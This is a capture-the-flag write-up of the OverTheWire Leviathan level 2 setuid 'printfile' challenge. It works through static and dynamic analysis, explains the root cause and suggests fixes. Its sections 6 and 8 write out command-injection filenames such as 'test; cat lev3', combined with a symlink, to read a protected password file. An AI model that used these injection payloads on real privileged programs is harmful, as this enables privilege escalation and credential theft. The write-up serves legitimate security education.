
# OverTheWire: Leviathan — Level 2 → Level 3

> Reverse Engineering | Linux Privilege Escalation | Command Injection

## Challenge Overview

| Property | Details |
|---|---|
| Platform | OverTheWire — Leviathan |
| Level | 2 → 3 |
| Binary | `printfile` |
| Architecture | ELF 32-bit, Intel 80386 |
| Vulnerability | OS Command Injection |
| Privilege Mechanism | SetUID |
| Tools | `file`, `strings`, `readelf`, `ltrace`, `objdump`, Linux shell |

## 1. Objective

The objective was to investigate the `printfile` executable, understand its internal implementation, identify its security weakness, and determine how user-controlled input could influence command execution.

Instead of immediately attempting to bypass the program, I approached the challenge through static analysis, dynamic analysis, and assembly-level inspection.

The investigation focused on three questions:

1. How does the binary validate the supplied filename?
2. How does it construct and execute the file-printing command?
3. Why does the program execute commands with elevated privileges?

---

## 2. Initial Reconnaissance

### Identify the binary

```bash
file printfile
```

This identifies the executable format, architecture, linking information, and other ELF metadata.

### Extract printable strings

```bash
strings printfile
```

Interesting strings:

```text
*** File Printer ***
Usage: %s filename
You cant have that file...
/bin/cat %s
```

The string `/bin/cat %s` suggested that the program constructs a command using the supplied filename.

However, strings alone do not establish how the input is processed.

### Inspect imported symbols

```bash
readelf -s printfile
```

Relevant functions:

| Function | Purpose |
|---|---|
| `access()` | Checks filesystem accessibility |
| `snprintf()` | Formats a string into a buffer |
| `geteuid()` | Retrieves the effective user ID |
| `setreuid()` | Changes real and effective user IDs |
| `system()` | Executes a shell command |
| `puts()` | Prints a string |

The combination of `system()` and `setreuid()` immediately deserved further investigation.

---

## 3. Dynamic Analysis — ltrace

To observe how the program uses these functions:

```bash
ltrace ./printfile /etc/hosts
```

Relevant output:

```text
access("/etc/hosts", 4) = 0

snprintf("/bin/cat /etc/hosts", 511,
         "/bin/cat %s", "/etc/hosts") = 19

geteuid() = 12002
geteuid() = 12002

setreuid(12002, 12002) = 0

system("/bin/cat /etc/hosts") = 0
```

### Execution sequence

1. `access()` checks whether the supplied file is readable.
2. `snprintf()` constructs a command string.
3. `geteuid()` retrieves the current effective UID.
4. `setreuid()` changes the real and effective UIDs.
5. `system()` executes the constructed command.

The important discovery:

**The user-controlled filename is inserted directly into a command that is subsequently passed to a shell.**

---

## 4. Static Analysis — Disassembly

Disassemble the executable:

```bash
objdump -d -M intel printfile
```

Locate `main` and examine the instructions.

### 4.1 Argument validation

```asm
cmp DWORD PTR [eax], 0x1
jg  804923a
```

The program checks whether the argument count is greater than one.

If no filename is provided, it prints the usage message.

### 4.2 File permission check

```asm
push 0x4
push eax
call access@plt

test eax, eax
je   804926e
```

Equivalent C:

```c
access(argv[1], R_OK);
```

`R_OK` has the value `4`.

- Return `0`: access check succeeds.
- Return `-1`: access check fails.

### 4.3 Command construction

```asm
push eax
push 0x804a04c
push 0x1ff
lea eax, [ebp-0x20c]
push eax
call snprintf@plt
```

Equivalent C:

```c
snprintf(buffer, 511, "/bin/cat %s", argv[1]);
```

The program inserts the supplied filename into a command string.

### 4.4 Privilege transition

```asm
call geteuid@plt
...
call geteuid@plt
...
call setreuid@plt
```

Equivalent C:

```c
setreuid(geteuid(), geteuid());
```

The executable changes its real and effective UIDs to the effective UID it already possesses.

This is significant because the executable is SetUID-enabled.

### 4.5 Command execution

```asm
lea eax, [ebp-0x20c]
push eax
call system@plt
```

Equivalent C:

```c
system(buffer);
```

`system()` invokes a shell to interpret and execute the command string.

---

## 5. Reconstructed C Implementation

Based on the observed behaviour and assembly:

```c
#include <stdio.h>
#include <unistd.h>

int main(int argc, char *argv[])
{
    char buffer[512];

    if (argc <= 1) {
        printf("Usage: %s filename\n", argv[0]);
        return -1;
    }

    if (access(argv[1], R_OK) != 0) {
        puts("You cant have that file...");
        return 1;
    }

    snprintf(buffer, 511, "/bin/cat %s", argv[1]);

    setreuid(geteuid(), geteuid());

    system(buffer);

    return 0;
}
```

This is a reconstructed approximation, not necessarily the original source code.

---

## 6. Identifying the Command Injection

The vulnerability originates from this operation:

```c
snprintf(buffer, 511, "/bin/cat %s", argv[1]);
```

The filename is inserted into a shell command without escaping shell metacharacters.

Consider:

```bash
./printfile '/tmp/test; whoami'
```

The program initially treats the entire argument as a filename:

```text
/tmp/test; whoami
```

The `access()` function checks that literal pathname.

If the file exists, the program constructs:

```bash
/bin/cat /tmp/test; whoami
```

When `system()` passes this string to the shell, the semicolon becomes a command separator.

The shell executes:

```bash
/bin/cat /tmp/test
whoami
```

The second command runs independently.

Observed output:

```text
cat: /tmp/test: No such file or directory
leviathan3
```

This confirmed that the injected command executed under the elevated account.

### Root cause

| Stage | Interpretation |
|---|---|
| `access()` | Filesystem pathname |
| `snprintf()` | String formatting |
| `system()` | Shell command interpretation |

The same input is interpreted differently at different stages.

This is the central command injection vulnerability.

---

## 7. Understanding the SetUID Behaviour

Inspect the permissions:

```bash
ls -l printfile
```

SetUID allows an executable to run with the effective user ID of its owner.

Linux processes have different user identifiers:

| UID | Meaning |
|---|---|
| Real UID | User who launched the process |
| Effective UID | Identity used for many permission checks |
| Saved SetUID | Allows certain privilege transitions |

An important detail is that `access()` normally checks permissions using the real UID and real GID.

In this binary, the check occurs before:

```c
setreuid(geteuid(), geteuid());
```

Therefore, the program checks the supplied path under the invoking user's identity, then executes the shell command after changing its real and effective identities.

This explains the different permission outcomes.

---

## 8. Symbolic Links and the Exploitation Approach

### Initial attempt

A symbolic link was created pointing to the protected password file:

```bash
ln -s /etc/leviathan_pass/leviathan3 /tmp/lev3
```

Then:

```bash
./printfile /tmp/lev3
```

This failed with:

```text
You cant have that file...
```

### Why did it fail?

`access()` follows symbolic links and checks the target's permissions.

Creating a symlink does not grant permission to read its target.

The check still happens before the privilege transition.

### Correct approach

The objective was to make `access()` validate a harmless file while the injected shell command accessed the protected file later.

First, create the symlink:

```bash
ln -sf /etc/leviathan_pass/leviathan3 /tmp/lev3
```

Move into `/tmp`:

```bash
cd /tmp
```

Create a literal filename containing shell syntax:

```bash
touch 'test; cat lev3'
```

Now execute the vulnerable binary:

```bash
~/printfile 'test; cat lev3'
```

### What happens internally?

The program validates:

```text
test; cat lev3
```

This is a literal filename in `/tmp`.

After validation, the program constructs:

```bash
/bin/cat test; cat lev3
```

The shell interprets it as:

```bash
/bin/cat test
cat lev3
```

The first command accesses the harmless dummy file.

The second command follows the relative symlink `lev3`, which points to:

```text
/etc/leviathan_pass/leviathan3
```

Because the command executes after the privilege transition, it can access the protected file.

The important distinction:

- `access()` validates the dummy filename.
- `system()` interprets the injected command.
- The injected command accesses the symlink under elevated privileges.

---

## 9. Why `snprintf()` Did Not Prevent the Vulnerability

A common misconception is that using `snprintf()` makes command construction safe.

It does not.

`snprintf()` limits how much data is written into a buffer. It does not escape shell syntax.

These are separate security concerns:

| Security concern | Relevant mechanism |
|---|---|
| Buffer overflow | Buffer-size limits |
| Command injection | Shell input handling |
| Filesystem permissions | UID/GID and access checks |

A program can use bounded string formatting and still be vulnerable to command injection.

---

## 10. How Should This Be Fixed?

The primary fix is to avoid passing user-controlled input through a shell.

Vulnerable implementation:

```c
snprintf(buffer, sizeof(buffer), "/bin/cat %s", argv[1]);
system(buffer);
```

Safer execution approach:

```c
execl("/bin/cat", "cat", argv[1], (char *)NULL);
```

Unlike `system()`, `execl()` executes the program directly with separate arguments.

The filename is treated as an argument rather than shell syntax.

Other important improvements:

1. Avoid unnecessary SetUID privileges.
2. Drop elevated privileges as soon as possible.
3. Validate filesystem access under the intended security identity.
4. Avoid trusting a pathname checked under one identity and used under another.
5. Consider opening the file directly and operating on a validated file descriptor.

Using `execl()` prevents this particular shell injection, but filesystem permissions and symlink handling still require careful design.

---

## 11. Tools and Their Roles

| Tool | Application |
|---|---|
| `file` | ELF identification |
| `strings` | Printable string extraction |
| `readelf` | ELF symbol inspection |
| `ltrace` | Dynamic library-call tracing |
| `objdump` | Assembly disassembly |
| `ln` | Symbolic link creation |
| `touch` | Dummy file creation |
| `ls` | Filesystem and permission inspection |

---

## 12. Key Takeaways

- SetUID executables can run with privileges different from those of the invoking user.
- Real UID and effective UID have different roles in Linux permission checks.
- `access()` follows symbolic links when checking their targets.
- `snprintf()` does not sanitize shell metacharacters.
- `system()` interprets shell operators such as `;`, `&&`, and `||`.
- A pathname validated by one function may be interpreted as shell syntax by another.
- Dynamic analysis and assembly inspection complement each other when reconstructing program behaviour.
- Privileged programs should avoid constructing shell commands from untrusted input.

## Conclusion

This challenge demonstrated how a seemingly simple file-printing utility can become a privilege escalation vulnerability through unsafe command construction.

The investigation combined ELF inspection, dynamic tracing, assembly analysis, Linux UID semantics, filesystem permissions, and symbolic link behaviour.

The most important lesson:

> Never assume that validating user input as data makes it safe to execute that input as part of a shell command.

